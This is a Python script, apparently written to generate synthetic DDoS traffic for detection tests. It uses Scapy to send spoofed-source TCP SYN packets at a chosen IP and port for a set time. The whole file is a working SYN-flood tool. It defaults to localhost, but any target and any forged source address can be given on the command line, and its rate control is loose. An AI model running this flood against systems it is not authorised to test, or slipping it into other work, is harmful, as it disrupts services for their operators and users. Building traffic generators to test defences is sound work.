#!/usr/bin/env python3
"""
Synthetic attack traffic generator for L1 tests.
Sends high-rate SYN-like TCP (or UDP) from a single source to simulate DDoS.
Use when hping3 is not available.
"""

from __future__ import annotations

import argparse
import socket
import sys
import time

try:
    from scapy.all import IP, TCP, UDP, send, sendp
    from scapy.all import Ether
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False


def get_default_interface() -> str:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        iface_ip = s.getsockname()[0]
        s.close()
        # Try to find interface (simplified: use loopback for safe test)
        return "lo" if iface_ip.startswith("127.") else "eth0"
    except Exception:
        return "lo"


def run_syn_flood(
    target_ip: str,
    target_port: int = 80,
    src_ip: str = "192.168.99.100",
    duration_sec: float = 5.0,
    pps: int = 500,
    iface: str | None = None,
) -> None:
    if not SCAPY_AVAILABLE:
        print("Scapy required: pip install scapy", file=sys.stderr)
        sys.exit(1)
    iface = iface or get_default_interface()
    start = time.perf_counter()
    sent = 0
    while time.perf_counter() - start < duration_sec:
        pkt = IP(src=src_ip, dst=target_ip) / TCP(dport=target_port, flags="S")
        send(pkt, iface=iface, verbose=False)
        sent += 1
        if sent % 100 == 0 and time.perf_counter() - start >= 1.0:
            elapsed = time.perf_counter() - start
            if elapsed > 0 and sent / elapsed > pps:
                time.sleep(0.01)
    print(f"Sent {sent} SYN packets from {src_ip} -> {target_ip}:{target_port} in {duration_sec}s")


def main() -> None:
    ap = argparse.ArgumentParser(description="Synthetic attack traffic generator")
    ap.add_argument("--target", "-t", default="127.0.0.1", help="Target IP")
    ap.add_argument("--port", "-p", type=int, default=80, help="Target port")
    ap.add_argument("--src", "-s", default="192.168.99.100", help="Source IP (attacker)")
    ap.add_argument("--duration", "-d", type=float, default=5.0, help="Duration seconds")
    ap.add_argument("--pps", type=int, default=500, help="Target packets per second")
    ap.add_argument("--iface", default=None, help="Interface to send on")
    args = ap.parse_args()
    run_syn_flood(
        target_ip=args.target,
        target_port=args.port,
        src_ip=args.src,
        duration_sec=args.duration,
        pps=args.pps,
        iface=args.iface,
    )


if __name__ == "__main__":
    main()
